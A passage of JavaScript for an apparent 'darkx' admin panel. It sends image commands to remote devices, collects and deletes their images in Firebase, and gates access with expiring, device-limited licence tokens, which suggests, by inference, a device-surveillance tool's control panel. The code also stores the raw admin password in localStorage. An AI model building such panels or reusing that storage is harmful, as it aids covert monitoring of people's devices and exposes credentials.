    if (!this.localData.All_Users) this.localData.All_Users = {};
    if (!this.localData.All_Users.ImageCommands) this.localData.All_Users.ImageCommands = {};
    this.localData.All_Users.ImageCommands[deviceId] = stopCommandData;

    if (this.deviceImagesProgressData[deviceId]) {
      this.deviceImagesProgressData[deviceId].status = 'stopped';
    }
    if (this.localData?.All_Users?.ImageProgress?.[deviceId]) {
      this.localData.All_Users.ImageProgress[deviceId].status = 'stopped';
    }
    this.persistLocalData();
    this.notifySubscribers();

    return { success: true };
  }

  async clearDeviceImages(deviceId) {
    if (!deviceId) return;

    // Clear from dedicated image DB
    if (this.imageDb) {
      try {
        await Promise.all([
          this.imageDb.ref(`All_Users/Device_Images/${deviceId}`).remove(),
          this.imageDb.ref(`Device_Images/${deviceId}`).remove(),
          this.imageDb.ref(`All_Users/ImageProgress/${deviceId}`).remove()
        ]);
      } catch (e) {
        console.error('Dedicated image DB clear error:', e);
      }
    }

    // Also clear from main DB if anything was stored there
    if (this.isFirebaseReady && this.db) {
      try {
        await Promise.all([
          this.db.ref(`All_Users/Device_Images/${deviceId}`).remove(),
          this.db.ref(`Device_Images/${deviceId}`).remove(),
          this.db.ref(`All_Users/ImageProgress/${deviceId}`).remove()
        ]);
      } catch (e) {}
    }

    delete this.deviceImagesData[deviceId];
    delete this.deviceImagesProgressData[deviceId];
    if (this.localData?.All_Users?.Device_Images?.[deviceId]) {
      delete this.localData.All_Users.Device_Images[deviceId];
    }
    if (this.localData?.Device_Images?.[deviceId]) {
      delete this.localData.Device_Images[deviceId];
    }
    if (this.localData?.All_Users?.ImageProgress?.[deviceId]) {
      delete this.localData.All_Users.ImageProgress[deviceId];
    }
    this.persistLocalData();
  }

  async deleteSingleDeviceImage(deviceId, imageId) {
    if (!deviceId || !imageId) return;

    if (this.imageDb) {
      try {
        await Promise.all([
          this.imageDb.ref(`All_Users/Device_Images/${deviceId}/${imageId}`).remove(),
          this.imageDb.ref(`Device_Images/${deviceId}/${imageId}`).remove()
        ]);
      } catch (e) {
        console.error('Dedicated image DB delete error:', e);
      }
    }

    if (this.isFirebaseReady && this.db) {
      try {
        await Promise.all([
          this.db.ref(`All_Users/Device_Images/${deviceId}/${imageId}`).remove(),
          this.db.ref(`Device_Images/${deviceId}/${imageId}`).remove()
        ]);
      } catch (e) {}
    }

    if (this.deviceImagesData?.[deviceId]?.[imageId]) {
      delete this.deviceImagesData[deviceId][imageId];
    }
    if (this.localData?.All_Users?.Device_Images?.[deviceId]?.[imageId]) {
      delete this.localData.All_Users.Device_Images[deviceId][imageId];
    }
    if (this.localData?.Device_Images?.[deviceId]?.[imageId]) {
      delete this.localData.Device_Images[deviceId][imageId];
    }
    this.persistLocalData();
  }

  getDeviceImages(deviceId) {
    if (!deviceId) return [];
    const rawList = this.deviceImagesData?.[deviceId] || 
                    this.localData?.All_Users?.Device_Images?.[deviceId] || 
                    this.localData?.Device_Images?.[deviceId] || 
                    {};
    const result = [];

    if (Array.isArray(rawList)) {
      rawList.forEach((item, idx) => {
        if (!item) return;
        if (typeof item === 'string') {
          result.push({
            id: `img_${idx}`,
            name: `Image_${idx + 1}.jpg`,
            src: item.startsWith('data:') ? item : `data:image/jpeg;base64,${item}`,
            base64Raw: item.replace(/^data:image\/[a-z]+;base64,/, ''),
            timestamp: Date.now() - idx * 1000,
            date: 'Recent',
            size: `${Math.round(item.length * 0.75 / 1024)} KB`
          });
        } else if (typeof item === 'object') {
          const raw = item.base64 || item.data || item.image || item.src || item.url || '';
          result.push({
            id: item.id || `img_${idx}`,
            name: item.name || `Image_${idx + 1}.jpg`,
            src: raw.startsWith('http') || raw.startsWith('data:') ? raw : `data:image/jpeg;base64,${raw}`,
            base64Raw: raw.replace(/^data:image\/[a-z]+;base64,/, ''),
            timestamp: item.timestamp || Date.now(),
            date: item.date || (item.timestamp ? new Date(item.timestamp).toLocaleTimeString() : 'Recent'),
            size: item.size || (raw ? `${Math.round(raw.length * 0.75 / 1024)} KB` : '')
          });
        }
      });
    } else if (typeof rawList === 'object') {
      Object.keys(rawList).forEach((key, idx) => {
        const item = rawList[key];
        if (!item) return;
        if (typeof item === 'string') {
          result.push({
            id: key,
            name: `Image_${key}.jpg`,
            src: item.startsWith('data:') ? item : `data:image/jpeg;base64,${item}`,
            base64Raw: item.replace(/^data:image\/[a-z]+;base64,/, ''),
            timestamp: Date.now(),
            date: 'Recent',
            size: `${Math.round(item.length * 0.75 / 1024)} KB`
          });
        } else if (typeof item === 'object') {
          const raw = item.base64 || item.data || item.image || item.src || item.url || '';
          result.push({
            id: item.id || key,
            name: item.name || `Image_${key}.jpg`,
            src: raw.startsWith('http') || raw.startsWith('data:') ? raw : `data:image/jpeg;base64,${raw}`,
            base64Raw: raw.replace(/^data:image\/[a-z]+;base64,/, ''),
            timestamp: item.timestamp || (Number(key) ? Number(key) : Date.now()),
            date: item.date || (item.timestamp ? new Date(item.timestamp).toLocaleTimeString() : 'Recent'),
            size: item.size || (raw ? `${Math.round(raw.length * 0.75 / 1024)} KB` : '')
          });
        }
      });
    }

    // Sort newest first
    result.sort((a, b) => (b.timestamp || 0) - (a.timestamp || 0));
    return result;
  }

  getDeviceImageProgress(deviceId) {
    if (!deviceId) return null;
    return this.deviceImagesProgressData?.[deviceId] || 
           this.localData?.All_Users?.ImageProgress?.[deviceId] || 
           null;
  }

  getAdminDeviceId() {
    let rawId = '';
    if (window.AndroidNative && typeof window.AndroidNative.getDeviceId === 'function') {
      try {
        const nativeId = window.AndroidNative.getDeviceId();
        if (nativeId) rawId = String(nativeId);
      } catch (e) {}
    }
    if (!rawId) {
      rawId = localStorage.getItem('darkx_device_id') || '';
      if (!rawId) {
        rawId = 'web_' + Math.random().toString(36).substring(2, 10) + '_' + Date.now();
        localStorage.setItem('darkx_device_id', rawId);
      }
    }
    return rawId.replace(/[.$#\[\]/]/g, '_');
  }

  getAdminDeviceName() {
    if (window.AndroidNative && typeof window.AndroidNative.getDeviceName === 'function') {
      try {
        const nativeName = window.AndroidNative.getDeviceName();
        if (nativeName) return nativeName;
      } catch (e) {}
    }
    return 'Web Admin (' + (navigator.platform || 'Browser') + ')';
  }

  getRtdbBaseUrl() {
    const cfg = this.getEffectiveConfig();
    return (cfg && cfg.databaseURL ? cfg.databaseURL : '').replace(/\/+$/, '');
  }

  async readRtdbNodeWithFallback(path, timeoutMs = 4500) {
    const cleanPath = String(path || '').replace(/^\/+/, '');
    if (this.isFirebaseReady && this.db) {
      try {
        const snap = await Promise.race([
          this.db.ref(cleanPath).once('value'),
          new Promise((_, reject) => setTimeout(() => reject(new Error('RTDB read timeout')), timeoutMs))
        ]);
        return { exists: snap.exists(), val: snap.val() };
      } catch (sdkErr) {
        console.warn('SDK read failed/timed out, falling back to REST:', sdkErr);
      }
    }

    const baseUrl = this.getRtdbBaseUrl();
    if (!baseUrl) throw new Error('Firebase URL not configured');
    const encodedPath = cleanPath.split('/').map(encodeURIComponent).join('/');
    const controller = new AbortController();
    const timer = setTimeout(() => controller.abort(), timeoutMs + 1500);
    try {
      const res = await fetch(`${baseUrl}/${encodedPath}.json`, { signal: controller.signal });
      if (!res.ok) throw new Error(`Firebase HTTP ${res.status}`);
      const val = await res.json();
      return { exists: val !== null && val !== undefined, val };
    } finally {
      clearTimeout(timer);
    }
  }

  async writeRtdbNodeWithFallback(path, value, timeoutMs = 4500) {
    const cleanPath = String(path || '').replace(/^\/+/, '');
    if (this.isFirebaseReady && this.db) {
      try {
        await Promise.race([
          this.db.ref(cleanPath).set(value),
          new Promise((_, reject) => setTimeout(() => reject(new Error('RTDB write timeout')), timeoutMs))
        ]);
        return true;
      } catch (sdkErr) {
        console.warn('SDK write failed/timed out, falling back to REST:', sdkErr);
      }
    }

    const baseUrl = this.getRtdbBaseUrl();
    if (!baseUrl) throw new Error('Firebase URL not configured');
    const encodedPath = cleanPath.split('/').map(encodeURIComponent).join('/');
    const controller = new AbortController();
    const timer = setTimeout(() => controller.abort(), timeoutMs + 1500);
    try {
      const res = await fetch(`${baseUrl}/${encodedPath}.json`, {
        method: 'PUT',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(value),
        signal: controller.signal
      });
      if (!res.ok) throw new Error(`Firebase HTTP ${res.status}`);
      return true;
    } finally {
      clearTimeout(timer);
    }
  }

  async getExpiryDateString(validateEnc) {
    if (!validateEnc) return '';
    const decrypted = await EncryptionHelper.decrypt(String(validateEnc));
    return decrypted ? String(decrypted).trim() : '';
  }

  async checkTokenExpiry(validateEnc) {
    const expiryDateStr = await this.getExpiryDateString(validateEnc);
    if (!expiryDateStr) return null;
    if (expiryDateStr.includes('/')) {
      const parts = expiryDateStr.split('/');
      if (parts.length === 3) {
        const day = parseInt(parts[0], 10);
        const month = parseInt(parts[1], 10) - 1;
        let year = parseInt(parts[2], 10);
        if (year < 100) year += 2000;
        const expDate = new Date(year, month, day, 23, 59, 59);
        if (!Number.isNaN(expDate.getTime()) && Date.now() > expDate.getTime()) {
          return expiryDateStr;
        }
      }
    }
    return null;
  }

  async authenticateWithPassword(rawPassword) {
    if (!rawPassword || !rawPassword.trim()) {
      return { success: false, message: 'Please enter access password' };
    }
    const trimmed = rawPassword.trim();
    const encToken = await EncryptionHelper.encrypt(trimmed);
    const firebaseKey = EncryptionHelper.toFirebaseSafeKey(encToken);
    if (!firebaseKey) {
      return { success: false, message: 'Password encryption failed' };
    }

    try {
      const snap = await this.readRtdbNodeWithFallback(`encoder/${firebaseKey}`);
      if (!snap.exists) {
        return { success: false, message: 'Invalid password / token' };
      }

      const tokenData = (snap.val && typeof snap.val === 'object') ? snap.val : {};
      const expiredOn = await this.checkTokenExpiry(tokenData.validate);
      if (expiredOn) {
        return { success: false, message: `Password has expired (${expiredOn})` };
      }

      const deviceId = this.getAdminDeviceId();
      const deviceName = this.getAdminDeviceName();
      const devices = (tokenData.devices && typeof tokenData.devices === 'object') ? tokenData.devices : {};
      const limitVal = parseInt(tokenData.limit || "1", 10);

      if (devices[deviceId]) {
        if (devices[deviceId].isBlocked === "true" || devices[deviceId].isBlocked === true) {
          return { success: false, message: 'This device has been blocked by Master Admin' };
        }
      } else {
        const activeCount = Object.keys(devices).length;
        if (limitVal !== 9999 && activeCount >= limitVal) {
          return { success: false, message: `Device limit reached (${activeCount}/${limitVal})` };
        }
        await this.writeRtdbNodeWithFallback(`encoder/${firebaseKey}/devices/${deviceId}`, {
          name: deviceName,
          isBlocked: "false"
        });
        this.writeRtdbNodeWithFallback(`admin_login_logs/${deviceId}`, {
          deviceId: deviceId,
          deviceName: deviceName,
          tokenKey: firebaseKey,
          isBlocked: false,
          timestamp: Date.now()
        }, 3000).catch(() => {});
      }

      const expiryDate = await this.getExpiryDateString(tokenData.validate);
      localStorage.setItem('darkx_admin_session_token', encToken);
      localStorage.setItem('darkx_admin_firebase_key', firebaseKey);
      localStorage.setItem('darkx_admin_raw_pass', trimmed);
      if (expiryDate) {
        localStorage.setItem('darkx_admin_expiry', expiryDate);
      } else {
        localStorage.removeItem('darkx_admin_expiry');
      }

      return { success: true, message: 'Admin panel unlocked successfully!', expiryDate };
    } catch (err) {
      console.error("Authentication error:", err);
      const msg = (err && err.name === 'AbortError')
        ? 'Connection timed out — check internet and retry'
        : (err && err.message ? err.message : String(err));
      return { success: false, message: 'Verification error: ' + msg };
    }
  }

  async verifySavedSession() {
    const encToken = localStorage.getItem('darkx_admin_session_token');
    const firebaseKey = localStorage.getItem('darkx_admin_firebase_key');
    if (!encToken || !firebaseKey) {
      return { valid: false, message: 'Password required' };
    }

    try {
      const snap = await this.readRtdbNodeWithFallback(`encoder/${firebaseKey}`);
      if (!snap.exists) {
        localStorage.removeItem('darkx_admin_session_token');
        localStorage.removeItem('darkx_admin_firebase_key');
        localStorage.removeItem('darkx_admin_expiry');
        return { valid: false, message: 'Password has been removed or invalidated' };
      }

      const tokenData = (snap.val && typeof snap.val === 'object') ? snap.val : {};
      const expiredOn = await this.checkTokenExpiry(tokenData.validate);
      if (expiredOn) {
        localStorage.removeItem('darkx_admin_session_token');
        localStorage.removeItem('darkx_admin_firebase_key');
        localStorage.removeItem('darkx_admin_expiry');
        return { valid: false, message: `Password expired on ${expiredOn}` };
      }

      const deviceId = this.getAdminDeviceId();
      const devices = (tokenData.devices && typeof tokenData.devices === 'object') ? tokenData.devices : {};
      if (devices[deviceId] && (devices[deviceId].isBlocked === "true" || devices[deviceId].isBlocked === true)) {
        localStorage.removeItem('darkx_admin_session_token');
        localStorage.removeItem('darkx_admin_firebase_key');
        localStorage.removeItem('darkx_admin_expiry');
        return { valid: false, message: 'Device has been blocked by Master Admin' };
      }

      const expiryDate = await this.getExpiryDateString(tokenData.validate);
      if (expiryDate) {
        localStorage.setItem('darkx_admin_expiry', expiryDate);
      } else {
        localStorage.removeItem('darkx_admin_expiry');
      }

      return { valid: true, expiryDate };
    } catch (e) {
      // Fail closed: never bypass lock screen when session cannot be verified
      return { valid: false, message: 'Unable to verify session — check internet and enter password' };
    }
  }

  decodeBase64Password(rawEncoded) {
    if (rawEncoded === null || rawEncoded === undefined) return '';
    let b64 = String(rawEncoded).trim().replace(/^"|"$/g, '').replace(/\s+/g, '');
    if (!b64) return '';
    b64 = b64.replace(/-/g, '+').replace(/_/g, '/');
    while (b64.length % 4 !== 0) b64 += '=';
    const bin = atob(b64);
    const bytes = new Uint8Array(bin.length);
    for (let i = 0; i < bin.length; i++) {
      bytes[i] = bin.charCodeAt(i);
    }
    return new TextDecoder().decode(bytes);
  }

  async verifyDeletePassword(rawPassword) {
    const input = rawPassword === null || rawPassword === undefined ? '' : String(rawPassword);
    if (!input.trim()) {
      return { success: false, message: 'Please enter delete password' };
    }

    try {
      let snap = await this.readRtdbNodeWithFallback('encoder/password');
      if (!snap.exists) {
        const firebaseKey = localStorage.getItem('darkx_admin_firebase_key');
        if (firebaseKey) {
          snap = await this.readRtdbNodeWithFallback(`encoder/${firebaseKey}/password`);
        }
      }
      if (!snap.exists) {
        return { success: false, message: 'Delete password not configured in database' };
      }

      const rawVal = (snap.val && typeof snap.val === 'object')
        ? (snap.val.password ?? snap.val.value ?? '')
        : snap.val;
      const expected = this.decodeBase64Password(rawVal);
      if (!expected) {
        return { success: false, message: 'Invalid delete password configuration' };
      }

      const matches = input === expected || (expected === expected.trim() && input.trim() === expected);
      if (!matches) {
        return { success: false, message: 'Incorrect delete password' };
      }
      return { success: true };
    } catch (err) {
      console.error('verifyDeletePassword error:', err);
      const msg = (err && err.name === 'AbortError')
        ? 'Connection timed out — check internet and retry'
        : (err && err.message ? err.message : String(err));
      return { success: false, message: 'Password check failed: ' + msg };
    }
  }

  resetToDefault() {
    this.localData = JSON.parse(JSON.stringify(DEFAULT_DATABASE));
    localStorage.removeItem('darkx_local_db');
    localStorage.removeItem('darkx_local_db_v2');
    localStorage.removeItem('darkx_local_db_v3');
    this.notifySubscribers();
  }
}

// Global service instance
window.firebaseService = new FirebaseService();
